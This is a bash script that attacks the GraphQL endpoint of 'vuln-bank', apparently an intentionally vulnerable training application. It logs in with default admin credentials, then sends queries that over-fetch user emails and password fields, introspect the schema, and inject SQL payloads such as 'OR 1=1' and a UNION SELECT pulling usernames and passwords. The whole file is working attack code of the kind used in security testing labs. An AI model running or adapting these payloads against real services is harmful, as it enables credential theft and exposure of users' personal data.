#!/usr/bin/env bash
# SQLi-GraphQL — vuln-bank GraphQL endpoint (port 8083)
TARGET=${1:-192.0.2.141}
PORT=8083

echo "[SQLi-GraphQL] Authenticating to vuln-bank..."
TOKEN=$(curl -s -X POST "http://$TARGET:$PORT/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin","password":"admin123"}' | \
  python3 -c "import sys,json; print(json.load(sys.stdin).get('token',''))" 2>/dev/null)

if [[ -z "$TOKEN" ]]; then
  echo "[WARN] Login failed — generating unauthenticated GraphQL probes"
fi

echo "[SQLi-GraphQL] Over-fetching nested user data..."
# Legitimate over-fetch (returns sender username/email — intended vulnerability)
curl -s --max-time 10 \
  -X POST "http://$TARGET:$PORT/graphql" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"query":"{ transactions { id amount sender { username email } } }"}' | head -c 300
echo ""

echo "[SQLi-GraphQL] Injection payloads via GraphQL arguments..."
QUERIES=(
  '{"query":"{ transactions { id amount sender { username email password } } }"}'
  '{"query":"{ __schema { types { name fields { name } } } }"}'
  '{"query":"{ transactions(id: \"1 OR 1=1--\") { id amount } }"}'
  '{"query":"{ user(id: \"1 UNION SELECT username,password FROM users--\") { id } }"}'
  '{"query":"{ transactions { id amount sender { username email } receiver { username email } } }"}'
)

for q in "${QUERIES[@]}"; do
  curl -s --max-time 10 \
    -X POST "http://$TARGET:$PORT/graphql" \
    -H "Authorization: Bearer $TOKEN" \
    -H "Content-Type: application/json" \
    -d "$q" | head -c 200
  echo ""
  sleep 0.3
done

echo "[SQLi-GraphQL] Complete"
